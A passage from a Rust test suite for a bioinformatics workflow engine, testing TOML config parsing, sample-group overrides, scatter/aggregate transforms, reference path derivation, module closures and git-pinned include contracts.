    assert!(rule_names.iter().any(|n| n.contains("SRR6357076")));
    assert!(
        !rule_names
            .iter()
            .any(|n| n.contains("S1") || n.contains("S2"))
    );
}

#[test]
fn override_samples_dedups_and_prunes_pairs() {
    let toml = r#"
        [workflow]
        name = "test"
        version = "1.0.0"

        [[sample_groups]]
        name = "cohort"
        samples = ["S1", "S2"]

        [[pairs]]
        pair_id = "P1"
        experiment = "S1"
        control = "S2"

        [[pairs]]
        pair_id = "P2"
        experiment = "S3"
        control = "S4"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    let kept = config
        .override_samples(&[
            "S3".to_string(),
            "S3".to_string(), // duplicate dropped
            "S4".to_string(),
        ])
        .unwrap();
    assert_eq!(kept, vec!["S3", "S4"]);
    // P1 (S1/S2) is gone; P2 (S3/S4) survives.
    assert_eq!(config.pairs.len(), 1);
    assert_eq!(config.pairs[0].pair_id, "P2");
    assert_eq!(
        config.config.get("pairs_list").and_then(|v| v.as_str()),
        Some("P2")
    );
}

#[test]
fn override_samples_prunes_stale_group_keys() {
    // Override drops the 'case' group — its injected samples_case key
    // must be pruned too, or expand_inputs keeps resolving the stale
    // list (a silent phantom-group reference). Loaded via from_file:
    // the samples_<group> injection happens on file load, not parse.
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("prune.oxoflow");
    std::fs::write(
        &path,
        r#"
        [workflow]
        name = "test"
        version = "1.0.0"

        [[sample_groups]]
        name = "cohort"
        samples = ["S1", "S2"]

        [[sample_groups]]
        name = "case"
        samples = ["S3"]
        "#,
    )
    .unwrap();
    let mut config = WorkflowConfig::from_file(&path).unwrap();
    assert!(config.config.contains_key("samples_case"));
    config
        .override_sample_groups(vec![SampleGroup {
            name: "cohort".to_string(),
            samples: vec!["A".to_string(), "B".to_string()],
            metadata: HashMap::new(),
        }])
        .unwrap();
    assert!(
        !config.config.contains_key("samples_case"),
        "stale samples_<group> key must be pruned"
    );
    assert_eq!(
        config
            .config
            .get("samples_cohort")
            .and_then(toml::Value::as_str),
        Some("A,B")
    );
}

#[test]
fn append_sample_groups_merges_and_adds_without_touching_pairs() {
    let toml = r#"
        [workflow]
        name = "test"
        version = "1.0.0"

        [[sample_groups]]
        name = "cohort"
        samples = ["S1", "S2"]

        [[pairs]]
        pair_id = "P1"
        experiment = "S1"
        control = "S2"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    let kept = config
        .append_sample_groups(vec![
            SampleGroup {
                name: "cohort".to_string(),
                samples: vec!["S2".to_string(), "S3".to_string()], // S2 dup, S3 new
                metadata: HashMap::new(),
            },
            SampleGroup {
                name: "case".to_string(),
                samples: vec!["C1".to_string()],
                metadata: HashMap::new(),
            },
        ])
        .unwrap();
    // Union with dedup, original order preserved; new group appended.
    assert_eq!(kept, vec!["S1", "S2", "S3", "C1"]);
    assert_eq!(config.sample_groups.len(), 2);
    assert_eq!(
        config.sample_groups[0].samples,
        vec!["S1".to_string(), "S2".to_string(), "S3".to_string()]
    );
    assert_eq!(config.sample_groups[1].name, "case");
    // Pairs untouched: append can only add samples, never drop sides.
    assert_eq!(config.pairs.len(), 1);
    assert_eq!(
        config
            .config
            .get("samples_list")
            .and_then(toml::Value::as_str),
        Some("S1,S2,S3,C1")
    );
    assert_eq!(
        config
            .config
            .get("samples_case")
            .and_then(toml::Value::as_str),
        Some("C1")
    );
}

#[test]
fn override_samples_uses_default_group_name_without_groups() {
    let toml = r#"
        [workflow]
        name = "test"
        version = "1.0.0"

        [[rules]]
        name = "align"
        input = ["raw/{sample}.fq"]
        output = ["aln/{sample}.bam"]
        shell = "touch {output}"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    let kept = config
        .override_samples(&["A".to_string(), "B".to_string()])
        .unwrap();
    assert_eq!(kept, vec!["A", "B"]);
    assert_eq!(config.sample_groups.len(), 1);
    assert_eq!(config.sample_groups[0].name, "samples");
}

#[test]
fn cleanup_chunks_is_not_settable_from_user_toml() {
    let toml = r#"
        [workflow]
        name = "test"
        version = "1.0.0"

        [[rules]]
        name = "step1"
        input = ["in.bam"]
        output = ["out.bam"]
        shell = "cp {input} {output}"
        cleanup_chunks = true
    "#;
    // E017 (audit B1): the engine-internal key is no longer silently
    // ignored — it is rejected as unknown, which is strictly safer than
    // the old behavior (a user setting it on a plain rule would silently
    // delete their real input files after success).
    let err = WorkflowConfig::parse(toml).unwrap_err();
    let msg = err.to_string();
    assert!(
        msg.contains("cleanup_chunks") && msg.contains("E017"),
        "parse must reject cleanup_chunks: {msg}"
    );
}

#[test]
fn temporary_rule_field_parses_and_defaults_false() {
    let toml = r#"
        [workflow]
        name = "test"
        version = "1.0.0"

        [[rules]]
        name = "keep"
        shell = "echo keep"

        [[rules]]
        name = "ephemeral"
        output = ["intermediate.bam"]
        shell = "echo ephemeral"
        temporary = true
    "#;
    let config = WorkflowConfig::parse(toml).unwrap();
    assert!(
        !config
            .rules
            .iter()
            .find(|r| r.name == "keep")
            .unwrap()
            .temporary,
        "temporary defaults to false"
    );
    assert!(
        config
            .rules
            .iter()
            .find(|r| r.name == "ephemeral")
            .unwrap()
            .temporary,
        "temporary = true parses"
    );
}

#[test]
fn transform_validation_missing_split_values() {
    let toml = r#"
        [workflow]
        name = "test"

        [[rules]]
        name = "bad_transform"
        input = ["sample.bam"]
        output = ["result.txt"]

        [rules.transform.split]
        by = "chr"

        [rules.transform]
        map = "process {chr}"

        [rules.transform.combine]
        shell = "merge"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    config.apply_defaults();
    let result = config.expand_wildcards();
    assert!(result.is_err());
    let err = result.unwrap_err().to_string();
    assert!(err.contains("no split values"));
}

#[test]
fn transform_validation_combine_without_shell_or_aggregate() {
    let toml = r###"
        [workflow]
        name = "test"

        [config]
        chromosomes = ["chr1"]

        [[rules]]
        name = "bad_combine"
        input = ["sample.bam"]
        output = ["result.vcf"]

        [rules.transform.split]
        by = "chr"
        values_from = "config.chromosomes"

        [rules.transform]
        map = "process {chr}"

        [rules.transform.combine]
        header = "# header without shell"
    "###;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    config.apply_defaults();
    let result = config.expand_wildcards();
    assert!(result.is_err());
    let err = result.unwrap_err().to_string();
    assert!(err.contains("no shell or aggregate method"));
}

#[test]
fn transform_inherits_threads_and_memory() {
    let toml = r#"
        [workflow]
        name = "test"

        [defaults]
        threads = 8
        memory = "16G"

        [config]
        chromosomes = ["chr1", "chr2"]

        [[rules]]
        name = "inherited_transform"
        input = ["sample.bam"]
        output = ["result.vcf"]

        [rules.transform.split]
        by = "chr"
        values_from = "config.chromosomes"

        [rules.transform]
        map = "process {chr}"

        [rules.transform.combine]
        shell = "merge"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();

    // All expanded rules should inherit defaults
    for rule in &config.rules {
        assert_eq!(rule.threads, Some(8));
        assert_eq!(rule.memory.as_deref(), Some("16G"));
    }
}

#[test]
fn transform_with_aggregate_concat() {
    let toml = r#"
        [workflow]
        name = "test"

        [config]
        chunks = ["part1", "part2"]

        [[rules]]
        name = "aggregate_test"
        input = ["data.txt"]
        output = ["combined.txt"]

        [rules.transform.split]
        by = "part"
        values_from = "config.chunks"

        [rules.transform]
        map = "process > .oxo-flow/chunks/{part}.txt"

        [rules.transform.combine]
        aggregate = true
        method = "concat"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();

    // Should have 2 map rules + 1 aggregate rule
    assert_eq!(config.rules.len(), 3);

    // Last rule should be aggregate
    let aggregate_rule = &config.rules[2];
    // Aggregate rule should use concat method
    assert!(aggregate_rule.shell.as_ref().unwrap().contains("cat"));
}

#[test]
fn transform_with_aggregate_json_merge() {
    let toml = r#"
        [workflow]
        name = "test"

        [config]
        chunks = ["part1"]

        [[rules]]
        name = "json_test"
        input = ["data.json"]
        output = ["merged.json"]

        [rules.transform.split]
        by = "part"
        values_from = "config.chunks"

        [rules.transform]
        map = "process > .oxo-flow/chunks/{part}.json"

        [rules.transform.combine]
        aggregate = true
        method = "json_merge"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();

    // Should have 1 map rule + 1 aggregate rule = 2 rules (only 1 chunk)
    assert_eq!(config.rules.len(), 2);

    // Aggregate rule should handle json
    let aggregate_rule = &config.rules[1];
    // For json_merge, the shell should use jq
    assert!(aggregate_rule.shell.as_ref().unwrap().contains("jq"));
}

#[test]
fn reference_def_parses_optional_environment() {
    let config: WorkflowConfig = toml::from_str(
        r#"
[workflow]
name = "test"

[[references]]
name = "bowtie2_index"
output = "refs/bowtie2/genome.fa.1.bt2"
build = "bowtie2-build refs/genome.fa refs/bowtie2/genome.fa"

[references.environment]
conda = "envs/bowtie2.yaml"
"#,
    )
    .unwrap();

    let reference = &config.references[0];
    let env = reference.environment.as_ref().expect("environment parsed");
    assert_eq!(env.conda.as_deref(), Some("envs/bowtie2.yaml"));
    // A reference without an environment leaves the field None.
    let bare: WorkflowConfig = toml::from_str(
        r#"
[workflow]
name = "test"

[[references]]
name = "faidx"
output = "refs/genome.fa.fai"
build = "samtools faidx refs/genome.fa"
"#,
    )
    .unwrap();
    assert!(bare.references[0].environment.is_none());
}

#[test]
fn reference_dir_derives_standard_paths() {
    let config: WorkflowConfig = toml::from_str(
        r#"
reference_dir = "/data/GRCh38"

[workflow]
name = "test"
"#,
    )
    .unwrap();

    let derived = config.derive_reference_paths();
    assert_eq!(
        derived.get("reference_fasta"),
        Some(&"/data/GRCh38/genome.fa".to_string())
    );
    assert_eq!(
        derived.get("gene_annotation"),
        Some(&"/data/GRCh38/genes.gtf".to_string())
    );
    assert_eq!(
        derived.get("bwa_index"),
        Some(&"/data/GRCh38/bwa/genome.fa".to_string())
    );
}

#[test]
fn reference_dir_explicit_overrides_derived() {
    let config: WorkflowConfig = toml::from_str(
        r#"
reference_dir = "/data/GRCh38"

[workflow]
name = "test"

[config]
reference_fasta = "/custom/genome.fa"
"#,
    )
    .unwrap();

    let derived = config.derive_reference_paths();
    // Should not derive reference_fasta since it's explicitly set
    assert_eq!(derived.get("reference_fasta"), None);
    // But should still derive others
    assert_eq!(
        derived.get("gene_annotation"),
        Some(&"/data/GRCh38/genes.gtf".to_string())
    );
}

#[test]
fn reference_dir_none_derives_nothing() {
    let config: WorkflowConfig = toml::from_str(
        r#"
[workflow]
name = "test"
"#,
    )
    .unwrap();

    let derived = config.derive_reference_paths();
    assert!(derived.is_empty());
}

#[test]
fn config_def_declarative_syntax() {
    let toml_str = r#"
[workflow]
name = "test"
version = "1.0.0"

[config]
database = { required = true, help = "Path to DB" }
threshold = { default = "1e-5", help = "E-value" }

[[rules]]
name = "s"
output = ["out.txt"]
shell = "echo {config.database} > {output[0]}"
"#;
    let config = WorkflowConfig::parse(toml_str).unwrap();
    assert_eq!(config.config_meta.len(), 2);
    assert!(config.config_meta["database"].required);
    assert_eq!(
        config.config_meta["database"].help.as_deref(),
        Some("Path to DB")
    );
    assert_eq!(
        config.config_meta["threshold"].default.as_deref(),
        Some("1e-5")
    );
    assert!(!config.config_meta["threshold"].required);
    // Config values are resolved from defaults when no CLI override
    assert_eq!(
        config.config.get("database").and_then(|v| v.as_str()),
        Some("") // required, no default → empty string
    );
    assert_eq!(
        config.config.get("threshold").and_then(|v| v.as_str()),
        Some("1e-5")
    );
}

#[test]
fn config_def_non_string_default_is_stringified() {
    // TOML users write `default = false` / `default = 30`. The old
    // `Option<String>` deserializer rejected those, and the silent
    // `if let Ok(..)` in `extract_declarative_config` left the raw inline
    // table as the runtime value: `{config.do_qc}` rendered TOML text into
    // the command and `when = "config.do_qc"` evaluated truthy.
    let toml_str = r#"
[workflow]
name = "test"
version = "1.0.0"

[config]
do_qc = { default = false, help = "run QC" }
retries = { default = 3, help = "retry count" }
ratio = { default = 0.5, help = "float default" }

[[rules]]
name = "s"
output = ["out.txt"]
shell = "echo {config.do_qc} {config.retries} {config.ratio} > {output[0]}"
"#;
    let config = WorkflowConfig::parse(toml_str).unwrap();
    assert_eq!(
        config.config.get("do_qc").and_then(|v| v.as_str()),
        Some("false"),
        "boolean default must become the runtime string value"
    );
    assert_eq!(
        config.config.get("retries").and_then(|v| v.as_str()),
        Some("3")
    );
    assert_eq!(
        config.config.get("ratio").and_then(|v| v.as_str()),
        Some("0.5")
    );
    assert_eq!(
        config.config_meta["do_qc"].default.as_deref(),
        Some("false")
    );
    assert_eq!(config.config_meta["retries"].default.as_deref(), Some("3"));
}

#[test]
fn config_def_array_default_is_a_hard_error() {
    // Arrays are not representable as a scalar default. Silently keeping the
    // raw table (old behavior) injected TOML text into every command that
    // referenced the key, so this must fail loudly at parse time.
    let toml_str = r#"
[workflow]
name = "test"
version = "1.0.0"

[config]
samples = { default = ["a", "b"], help = "sample list" }

[[rules]]
name = "s"
output = ["out.txt"]
shell = "echo {config.samples} > {output[0]}"
"#;
    let err = WorkflowConfig::parse(toml_str).unwrap_err();
    let msg = err.to_string();
    assert!(
        msg.contains("samples") && msg.contains("default"),
        "error must name the offending key and field: {msg}"
    );
}

#[test]
fn sensitive_only_inline_config_registers_metadata() {
    // issue #99 B1: the declarative-config promotion trigger was
    // default/required/help only, so a sensitive-ONLY declaration
    // silently stayed an unparsed inline table and the value was never
    // masked. The declaration must register its metadata; the value
    // itself comes from a CLI override or profile at run time.
    let config = WorkflowConfig::parse(
        r#"
        [workflow]
        name = "test"
        version = "1.0.0"

        [config]
        api_token = { sensitive = true }
        "#,
    )
    .unwrap();
    assert!(
        config.config_meta["api_token"].sensitive,
        "sensitive flag must register in config_meta"
    );
    assert_eq!(
        config.config.get("api_token").and_then(|v| v.as_str()),
        Some(""),
        "no default: the runtime value is empty until overridden"
    );
}

#[test]
fn expansion_templates_track_the_fan_out_source() {
    // Issue #74 phase 3: array grouping needs the TEMPLATE name each
    // expanded instance came from. The expansion records it for every
    // fan-out path (scatter, values, pairs) so the cluster driver never
    // guesses from instance-name suffixes.
    let toml = r#"
        [workflow]
        name = "t"
        version = "1.0.0"

        [[values]]
        name = "assembler"
        values = ["spades"]

        [[pairs]]
        pair_id = "P1"
        experiment = "E1"
        control = "C1"

        [[rules]]
        name = "align"
        output = ["out/{pair_id}/{assembler}.bam"]
        shell = "echo hi"

        [[rules]]
        name = "qc"
        scatter = { variable = "treatment", values = ["control", "treated"] }
        output = ["qc/{treatment}.tsv"]
        shell = "echo hi"

        [[rules]]
        name = "plain"
        output = ["p.txt"]
        shell = "echo hi"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    config.expand_wildcards().unwrap();

    // The pair-expanded instance maps back to "align".
    let align_instance = config
        .rules
        .iter()
        .find(|r| r.name.starts_with("align_"))
        .expect("pair instance must exist");
    assert_eq!(
        config.template_of(&align_instance.name),
        Some("align"),
        "pair-expanded instances must track their template"
    );

    // Scatter instances map back to "qc".
    assert_eq!(config.template_of("qc_control"), Some("qc"));
    assert_eq!(config.template_of("qc_treated"), Some("qc"));

    // A rule that never fanned out has no template entry.
    assert_eq!(config.template_of("plain"), None);
}

#[test]
fn module_closure_wires_config_routed_contract_producers() {
    // Issue #468: the contract declares the input concretely while the
    // host producer declares it through a config-routed template — the
    // same wiring. Raw-string producer maps silently dropped the producer
    // from the `--module` closure, so a partial run executed the module
    // without its upstream.
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(
        dir.path().join("m.oxoflow"),
        r#"[workflow]
name = "m"
version = "1.0.0"

[[rules]]
name = "step"
input = ["raw.fq"]
output = ["out.bam"]
shell = "true"
"#,
    )
    .unwrap();
    let host = r#"[workflow]
name = "host"
version = "1.0.0"

[config]
raw_dir = "data"

[[include]]
path = "m.oxoflow"
name = "mapper"
inputs = ["data/raw.fq"]
outputs = ["out.bam"]

[[rules]]
name = "fetch"
output = ["{config.raw_dir}/raw.fq"]
shell = "true"

[[rules]]
name = "unrelated"
output = ["u.txt"]
shell = "true"
"#;
    let wf = dir.path().join("host.oxoflow");
    std::fs::write(&wf, host).unwrap();
    let config = WorkflowConfig::from_file(&wf).unwrap();
    let closure = config.module_closure("mapper").expect("module exists");
    assert!(
        closure.contains(&"fetch".to_string()),
        "the config-routed declared-input producer must join the closure: {closure:?}"
    );

    // The contract validation must accept the same wiring: the declared
    // concrete input IS produced (by the config-routed host rule), and the
    // module output declared concretely while produced through a
    // config-routed module template is not an error.
    let (errors, _warnings) = config.check_include_contracts();
    assert!(
        !errors
            .iter()
            .any(|e| e.contains("not produced by any rule")),
        "config-routed producer wiring must satisfy the contract: {errors:?}"
    );
}

#[test]
fn module_closure_includes_contract_input_producers() {
    // Issue #112 elasticity: `--module` must include the host rules
    // producing the module's declared concrete inputs, so a partial
    // run of the module alone has everything it needs wired.
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(
        dir.path().join("m.oxoflow"),
        r#"[workflow]
name = "m"
version = "1.0.0"

[[rules]]
name = "step"
input = ["raw.fq"]
output = ["out.bam"]
shell = "true"
"#,
    )
    .unwrap();
    let host = r#"[workflow]
name = "host"
version = "1.0.0"

[[include]]
path = "m.oxoflow"
name = "mapper"
inputs = ["raw.fq"]
outputs = ["out.bam"]

[[rules]]
name = "fetch"
output = ["raw.fq"]
shell = "true"

[[rules]]
name = "unrelated"
output = ["u.txt"]
shell = "true"
"#;
    let wf = dir.path().join("host.oxoflow");
    std::fs::write(&wf, host).unwrap();
    let config = WorkflowConfig::from_file(&wf).unwrap();
    let closure = config.module_closure("mapper").expect("module exists");
    assert!(
        closure.contains(&"step".to_string()),
        "module rules: {closure:?}"
    );
    assert!(
        closure.contains(&"fetch".to_string()),
        "the declared-input producer must join the closure: {closure:?}"
    );
    assert!(
        !closure.contains(&"unrelated".to_string()),
        "unrelated rules must stay out: {closure:?}"
    );
}

#[test]
fn module_closure_resolves_complementary_when_gates_to_satisfiable_producer() {
    // Issue #915 Bug 1: two rules share one output path behind
    // complementary `when` gates. The gated-off rule's output must not
    // claim the producer slot — the closure must wire the satisfiable
    // sibling, and the gated-off template must not stay a member (its
    // wildcard-gated instances never instantiated, so target resolution
    // aborted with `rule not found`).
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(
        dir.path().join("m.oxoflow"),
        r#"[workflow]
name = "m"
version = "1.0.0"

[[rules]]
name = "step"
input = ["raw.fq"]
output = ["out.bam"]
shell = "true"
"#,
    )
    .unwrap();
    let host = r#"[workflow]
name = "host"
version = "1.0.0"

[config]
mode = "tumoronly"

[[include]]
path = "m.oxoflow"
name = "mapper"
inputs = ["raw.fq"]
outputs = ["out.bam"]

[[rules]]
name = "fetch_paired"
output = ["raw.fq"]
when = "config.mode == 'paired'"
shell = "true"

[[rules]]
name = "fetch_tumoronly"
output = ["raw.fq"]
when = "config.mode != 'paired'"
shell = "true"
"#;
    let wf = dir.path().join("host.oxoflow");
    std::fs::write(&wf, host).unwrap();
    let config = WorkflowConfig::from_file(&wf).unwrap();
    let closure = config.module_closure("mapper").expect("module exists");
    assert!(
        closure.contains(&"fetch_tumoronly".to_string()),
        "the satisfiable complementary-gate producer must join the closure: {closure:?}"
    );
    assert!(
        !closure.contains(&"fetch_paired".to_string()),
        "the when-false complementary-gate producer must stay out: {closure:?}"
    );
}

#[test]
fn module_closure_drops_wildcard_gated_member_templates() {
    // Issue #915 Bug 1 (expansion half): a module member whose
    // wildcard-gated instances were all pruned at fan-out has no node in
    // the instantiated DAG — keeping the template name in the closure made
    // `--module` abort with `rule not found`.
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(
        dir.path().join("m.oxoflow"),
        r#"[workflow]
name = "m"
version = "1.0.0"

[[rules]]
name = "sv_paired"
input = ["bam/{pair_id}.bam"]
when = "wildcard.control != ''"
output = ["sv/{pair_id}.tsv"]
shell = "true"

[[rules]]
name = "sv_tumoronly"
input = ["bam/{pair_id}.bam"]
when = "wildcard.control == ''"
output = ["sv/{pair_id}.tsv"]
shell = "true"
"#,
    )
    .unwrap();
    let host = r#"[workflow]
name = "host"
version = "1.0.0"

[[pairs]]
pair_id = "Pt01"
experiment = "Pt01-TD"

[[include]]
path = "m.oxoflow"
name = "clinical"

[[rules]]
name = "bam"
input = ["raw/{pair_id}.bam"]
output = ["bam/{pair_id}.bam"]
shell = "true"
"#;
    let wf = dir.path().join("host.oxoflow");
    std::fs::write(&wf, host).unwrap();
    let mut config = WorkflowConfig::from_file(&wf).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();
    let closure = config.module_closure("clinical").expect("module exists");
    assert_eq!(
        closure,
        vec!["sv_tumoronly".to_string()],
        "the gated-off template produced no instance and must be dropped; the surviving \
         tumor-only template stays a member. The host pair-patterned producer joins \
         through the DAG dependency machinery, not this closure: {closure:?}"
    );
}

#[test]
fn module_closure_keeps_when_true_members_and_skips_when_false_producers_only() {
    // Guard rail for the #915 producer-map skip: a rule with NO `when` and
    // a rule whose `when` evaluates TRUE keep their producer slots; the
    // skip applies only to rules whose `when` evaluates false.
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(
        dir.path().join("m.oxoflow"),
        r#"[workflow]
name = "m"
version = "1.0.0"

[[rules]]
name = "step"
input = ["raw.fq"]
output = ["out.bam"]
shell = "true"
"#,
    )
    .unwrap();
    let host = r#"[workflow]
name = "host"
version = "1.0.0"

[config]
mode = "paired"

[[include]]
path = "m.oxoflow"
name = "mapper"
inputs = ["raw.fq"]
outputs = ["out.bam"]

[[rules]]
name = "fetch_plain"
output = ["raw.fq"]
shell = "true"

[[rules]]
name = "fetch_when_true"
output = ["raw2.fq"]
when = "config.mode == 'paired'"
shell = "true"

[[rules]]
name = "fetch_when_false"
output = ["raw3.fq"]
when = "config.mode != 'paired'"
shell = "true"
"#;
    let wf = dir.path().join("host.oxoflow");
    std::fs::write(&wf, host).unwrap();
    let config = WorkflowConfig::from_file(&wf).unwrap();
    let closure = config.module_closure("mapper").expect("module exists");
    // fetch_plain wins the raw.fq slot (first declaration, never gated) —
    // the module's declared input wires to it. fetch_when_true and
    // fetch_when_false produce inputs no contract declares, so neither
    // enters the closure directly; the when-false skip is exercised by
    // module_closure_resolves_complementary_when_gates_to_satisfiable_producer
    // (there the when-false sibling competes for the SAME slot).
    assert!(closure.contains(&"fetch_plain".to_string()), "{closure:?}");
    assert!(
        !closure.contains(&"fetch_when_false".to_string()),
        "when-false producers must not join the closure: {closure:?}"
    );
}

#[test]
fn include_from_git_repo_resolves_path_inside_checkout() {
    // Issue #112: includes may come from a pinned git repository
    // (repo + ref + path) — the versioned-module composition story.
    // A LOCAL git repo keeps the test network-free (file:// clone).
    let dir = tempfile::tempdir().unwrap();
    let repo = dir.path().join("mods");
    std::fs::create_dir_all(&repo).unwrap();
    std::fs::write(
        repo.join("qc.oxoflow"),
        r#"[workflow]
name = "qc"
version = "1.0.0"

[[rules]]
name = "fastqc"
output = ["qc.html"]
shell = "true"
"#,
    )
    .unwrap();
    let git = |args: &[&str]| {
        std::process::Command::new("git")
            .args(args)
            .current_dir(&repo)
            .output()
            .unwrap();
    };
    git(&["init"]);
    git(&["config", "user.email", "t@t"]);
    git(&["config", "user.name", "t"]);
    git(&["add", "qc.oxoflow"]);
    git(&["commit", "-m", "qc"]);
    git(&["tag", "v1.0.0"]);

    let host = format!(
        r#"[workflow]
name = "host"
version = "1.0.0"

[[include]]
repo = "file://{}"
ref = "v1.0.0"
path = "qc.oxoflow"

[[rules]]
name = "use"
input = ["qc.html"]
output = ["u.txt"]
shell = "true"
"#,
        repo.display()
    );
    let wf = dir.path().join("host.oxoflow");
    std::fs::write(&wf, host).unwrap();
    let config = WorkflowConfig::from_file(&wf).unwrap();
    assert!(
        config.rules.iter().any(|r| r.name == "fastqc"),
        "the module's rule must resolve from the pinned repo"
    );
    // Issue #899: the resolution must record provenance — repo@ref plus the
    // checkout's exact HEAD SHA — so run/resume pairs can prove the module
    // did not drift between activations.
    assert_eq!(config.include_provenance.len(), 1, "one repo-include");
    let prov = &config.include_provenance[0];
    assert_eq!(prov.repo, format!("file://{}", repo.display()));
    assert_eq!(prov.git_ref, "v1.0.0");
    assert_eq!(prov.path, "qc.oxoflow");
    assert_eq!(prov.resolved_sha.len(), 40, "full SHA recorded");
    // The recorded SHA must be the tag's commit.
    let expected = String::from_utf8(
        std::process::Command::new("git")
            .args(["-C", repo.to_str().unwrap(), "rev-parse", "v1.0.0^{commit}"])
            .output()
            .unwrap()
            .stdout,
    )
    .unwrap()
    .trim()
    .to_string();
    assert_eq!(prov.resolved_sha, expected);

    // Issue #899 (review MAJOR): a module that itself pulls a repo-include
    // must have that nested include's provenance merged into the host's
    // list — not silently dropped with the consumed inc_config.
    let nested_mods = dir.path().join("nested");
    std::fs::create_dir_all(&nested_mods).unwrap();
    std::fs::write(
        nested_mods.join("inner.oxoflow"),
        r#"[workflow]
name = "inner"
version = "1.0.0"

[[rules]]
name = "inner_stat"
output = ["inner.txt"]
shell = "true"
"#,
    )
    .unwrap();
    let git2 = |args: &[&str]| {
        std::process::Command::new("git")
            .args(args)
            .current_dir(&nested_mods)
            .output()
            .unwrap();
    };
    git2(&["init"]);
    git2(&["config", "user.email", "t@t"]);
    git2(&["config", "user.name", "t"]);
    git2(&["add", "inner.oxoflow"]);
    git2(&["commit", "-m", "inner"]);
    git2(&["tag", "v0.1.0"]);
    std::fs::write(
        repo.join("wrapper.oxoflow"),
        format!(
            r#"[workflow]
name = "wrapper"
version = "1.0.0"

[[include]]
repo = "file://{}"
ref = "v0.1.0"
path = "inner.oxoflow"

[[rules]]
name = "wrap"
input = ["inner.txt"]
output = ["wrap.txt"]
shell = "true"
"#,
            nested_mods.display()
        ),
    )
    .unwrap();
    git(&["add", "wrapper.oxoflow"]);
    git(&["commit", "-m", "wrapper"]);
    git(&["tag", "-f", "v1.0.0"]);
    git(&["rev-parse", "v1.0.0^{commit}"]);

    let host2 = format!(
        r#"[workflow]
name = "host2"
version = "1.0.0"

[[include]]
repo = "file://{}"
ref = "v1.0.0"
path = "wrapper.oxoflow"

[[rules]]
name = "use2"
input = ["wrap.txt"]
output = ["u2.txt"]
shell = "true"
"#,
        repo.display()
    );
    let wf2 = dir.path().join("host2.oxoflow");
    std::fs::write(&wf2, host2).unwrap();
    let config2 = WorkflowConfig::from_file(&wf2).unwrap();
    assert!(
        config2.rules.iter().any(|r| r.name == "inner_stat"),
        "the nested module's rule must resolve transitively"
    );
    assert_eq!(
        config2.include_provenance.len(),
        2,
        "both the direct and the nested repo-include must be recorded"
    );
    let nested = config2
        .include_provenance
        .iter()
        .find(|p| p.repo == format!("file://{}", nested_mods.display()))
        .expect("nested include provenance merged");
    assert_eq!(nested.git_ref, "v0.1.0");
    assert_eq!(nested.path, "inner.oxoflow");
    assert_eq!(nested.resolved_sha.len(), 40);
}

#[test]
fn include_contract_unwired_input_is_an_error() {
    // Issue #112 module slice: a module that DECLARES an input nobody
    // produces must fail validation with the wiring gap named — instead
    // of the rule dying at runtime on a missing file.
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(
        dir.path().join("qc.oxoflow"),
        r#"[workflow]
name = "qc"
version = "1.0.0"

[[rules]]
name = "fastqc"
input = ["raw/sample.fq"]
output = ["qc/sample.html"]
shell = "true"
"#,
    )
    .unwrap();
    let host = r#"[workflow]
name = "host"
version = "1.0.0"

[[include]]
path = "qc.oxoflow"
inputs = ["raw/sample.fq"]
outputs = ["qc/sample.html"]

[[rules]]
name = "final"
input = ["qc/sample.html"]
output = ["final.txt"]
shell = "true"
"#;
    let wf = dir.path().join("host.oxoflow");
    std::fs::write(&wf, host).unwrap();
    let err = WorkflowConfig::from_file(&wf).unwrap_err();
    let msg = format!("{err}");
    assert!(
        msg.contains("raw/sample.fq"),
        "the error must name the unwired input: {msg}"
    );
}

#[test]
fn include_contract_checks_declared_outputs_and_encapsulation() {
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(
        dir.path().join("qc.oxoflow"),
        r#"[workflow]
name = "qc"
version = "1.0.0"

[[rules]]
name = "fastqc"
input = ["raw/sample.fq"]
output = ["qc/sample.html"]
shell = "true"

[[rules]]
name = "internal"
input = ["qc/sample.html"]
output = ["qc/tmp.bin"]
shell = "true"
"#,
    )
    .unwrap();
    // (a) a declared output that no module rule produces = error
    let bad_host = r#"[workflow]
name = "host"
version = "1.0.0"

[[include]]
path = "qc.oxoflow"
inputs = ["raw/sample.fq"]
outputs = ["qc/nope.html"]

[[rules]]
name = "rawmaker"
output = ["raw/sample.fq"]
shell = "true"
"#;
    let wf = dir.path().join("bad.oxoflow");
    std::fs::write(&wf, bad_host).unwrap();
    let err = WorkflowConfig::from_file(&wf).unwrap_err();
    assert!(
        format!("{err}").contains("qc/nope.html"),
        "the error must name the unproduced declared output"
    );

    // (b) host reading an UNDECLARED module-internal file = warning
    let host2 = r#"[workflow]
name = "host"
version = "1.0.0"

[[include]]
path = "qc.oxoflow"
inputs = ["raw/sample.fq"]
outputs = ["qc/sample.html"]

[[rules]]
name = "rawmaker"
output = ["raw/sample.fq"]
shell = "true"

[[rules]]
name = "peeker"
input = ["qc/tmp.bin"]
output = ["peek.txt"]
shell = "true"
"#;
    let wf2 = dir.path().join("ok.oxoflow");
    std::fs::write(&wf2, host2).unwrap();
    let config = WorkflowConfig::from_file(&wf2).unwrap();
    let (errors, warnings) = config.check_include_contracts();
    assert!(errors.is_empty(), "unexpected errors: {errors:?}");
    assert!(
        warnings.iter().any(|w| w.contains("qc/tmp.bin")),
        "encapsulation warning must name the internal file: {warnings:?}"
    );
}

#[test]
fn include_contract_warns_on_wildcarded_internal_reads() {
    // Wildcarded host inputs cannot be resolved through the
    // exact-string producer map, and they form no DAG edge (placeholder
